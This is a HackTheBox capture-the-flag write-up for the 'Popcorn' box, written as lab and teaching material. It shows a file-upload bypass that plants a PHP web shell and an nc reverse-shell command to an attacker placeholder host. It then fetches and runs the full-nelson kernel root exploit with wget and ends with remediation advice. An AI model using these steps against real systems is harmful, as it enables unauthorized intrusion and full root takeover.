


# HTB: Popcorn — Writeup
![](images/1.png)
**Target:** `10.129.5.172` (`popcorn.htb`)  
**Difficulty:** Medium  
**Tags:** CTF, HackTheBox, Web Upload RCE, Linux Kernel Privilege Escalation

## Overview

Popcorn is a Linux box running an old Apache/PHP stack hosting a torrent-sharing web application. Initial access is gained through an unrestricted file upload on the torrent screenshot feature, bypassed with a Burp Suite content-type swap. Root is obtained via a local Linux kernel exploit (`full-nelson`).

## 1. Reconnaissance

Initial scan against the host:
![](images/2.png)

```
sudo ./quickrecon_pro.sh -f -a -m default 10.129.5.172
```

Open ports:

|Port|Service|Version|
|---|---|---|
|22|ssh|OpenSSH 5.1p1 Debian 6ubuntu2 (Ubuntu)|
|80|http|Apache httpd 2.2.12|

The HTTP service resolved to the hostname `popcorn.htb`, which was added to `/etc/hosts`.

## 2. Web Enumeration

Directory/extension 
![](images/3.png)
```
[200] http://10.129.5.172:80/test
[200] http://10.129.5.172:80/test.php
[301] http://10.129.5.172:80/torrent
[403] http://10.129.5.172:80/.htaccess
[403] http://10.129.5.172:80/.htpasswd.old
[403] http://10.129.5.172:80/.htpasswd.php
[403] http://10.129.5.172:80/cgi-bin
```

The `/torrent` path is a torrent-sharing web application (ruTorrent-style) that supports:

- Account creation
- Torrent file upload
- Torrent screenshot upload (on the "edit listing" page)

3. Exploitation — Unrestricted File Upload → RCE
![](images/4.png)
![](images/5.png)
![](images/6.png)
![](images/7.png)
![](images/8.png)
![](images/10.png)


After creating an account, a torrent file is uploaded first (either an existing one grabbed from the site, or a newly created one). Once the torrent listing exists, its edit page exposes a screenshot upload option — it is only after the torrent upload that this screenshot feature becomes available. Due to weak server-side validation, this feature can be abused to upload a PHP web shell.
![](images/11.png)

The upload enforces two checks:

The filename must have a valid image extension.
The Content-Type of the uploaded file in the POST request must be image/png.

Bypassing check 1: name the payload with a double extension so it still ends in an image extension while still being interpreted as PHP by Apache (e.g. writeup.png.php):

php
<?php echo shell_exec($_GET['cmd']); ?>

Bypassing check 2: intercept the upload request in Burp Suite and change the Content-Type of the file part from application/php (or similar) to image/png. The server only inspects the declared content type, not the actual file contents, so this is sufficient to pass validation while still storing the file as a .php-executable script.
![](images/14.png)

Once uploaded, the web shell is reachable under the torrent app's upload directory and accepts commands via the cmd parameter:
![](images/12.png)
![](images/13.png)

http://popcorn.htb/torrent/upload/writeup.png.php?cmd=<command>
```

```

### Getting a shell

Start a listener locally:

```bash
nc -nvlp 1234
```

Trigger a reverse shell via the web shell:

```
http://popcorn.htb/torrent/upload/writeup.png.php?cmd=nc -e /bin/sh <attacker_ip> <attacker_port>
```

On the listener:

```
nc -lvnp 369
listening on [any] 369 ...
connect to [attacker_ip] from (UNKNOWN) [10.129.5.172] <port>
```

Upgrade to a semi-interactive TTY:

```bash
python -c 'import pty; pty.spawn("/bin/sh")'
```

## 4. Privilege Escalation — Kernel Exploit (full-nelson)

The target is running an old Ubuntu kernel vulnerable to the `full-nelson` local root exploit (chains several Econet-related kernel bugs: CVE-2009-2692 / CVE-2010-3848 / CVE-2010-3850 / CVE-2010-4073).

Fetch the exploit (either directly from the target, if outbound access exists, or by hosting it on an attacker-controlled HTTP server and pulling it from the victim):
![](images/17.png)

```bash
# Direct download (if the target has outbound internet access)
wget https://github.com/lucyoa/kernel-exploits/raw/master/full-nelson/full-nelson

# Or serve it from the attacker box and pull it over
wget http://<attacker_ip>:8000/full-nelson
```

Make it executable and run it:

```bash
chmod +x full-nelson
./full-nelson
```

Output:

```
[*] Resolving kernel addresses...
 [+] Resolved econet_ioctl to 0xf8456280
 [+] Resolved econet_ops to 0xf8456360
 [+] Resolved commit_creds to 0xc01645d0
 [+] Resolved prepare_kernel_cred to 0xc01647d0
[*] Calculating target...
[*] Triggering payload...
[*] Got root!
```

Confirm root and grab the flag:

```bash
whoami
# root

cat /root/root.txt
# 8d036f282904dbcc313db6ec2fc803be
```
![](images/18.png)

## 5. Summary

|Stage|Technique|
|---|---|
|Enumeration|`nmap`/`ffuf`-based recon of open ports and web directories|
|Foothold|Unrestricted file upload (extension + Content-Type bypass) on the torrent app's screenshot upload → PHP web shell → reverse shell|
|Privilege Escalation|`full-nelson` local kernel exploit (Econet kernel bugs)|

## Lessons / Remediation

- Validate uploaded file contents (magic bytes, re-encoding) rather than trusting client-supplied `Content-Type` headers or filename extensions.
- Store uploaded files outside the webroot, or serve them with a configuration that disables script execution for upload directories.
- Keep the kernel patched — this host's kernel predates fixes for the Econet local privilege-escalation chain used here.
